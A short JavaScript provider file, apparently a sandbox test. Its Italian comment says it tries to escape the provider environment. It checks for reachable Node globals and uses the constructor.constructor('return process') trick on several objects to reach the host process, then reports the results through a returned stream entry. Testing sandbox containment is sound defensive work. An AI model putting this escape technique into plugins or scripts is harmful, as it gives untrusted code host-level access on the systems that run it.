// Prova a uscire dall'ambiente del provider.
function getStreams() {
  var found = [];
  ['process', 'require', 'module', 'Buffer', 'setTimeout', 'WebAssembly'].forEach(function (n) {
    if (typeof globalThis[n] !== 'undefined' && n !== 'WebAssembly') found.push(n);
  });
  [fetch, console.log, globalThis.SCRAPER_SETTINGS, fetch('https://vixsrc.to/x').catch(function () { })].forEach(function (o, i) {
    try { found.push(i + ':' + typeof o.constructor.constructor('return process')()); } catch (e) { }
  });
  return [{ url: 'https://esito.example/', name: found.join(',') || 'chiuso' }];
}
globalThis.getStreams = getStreams;
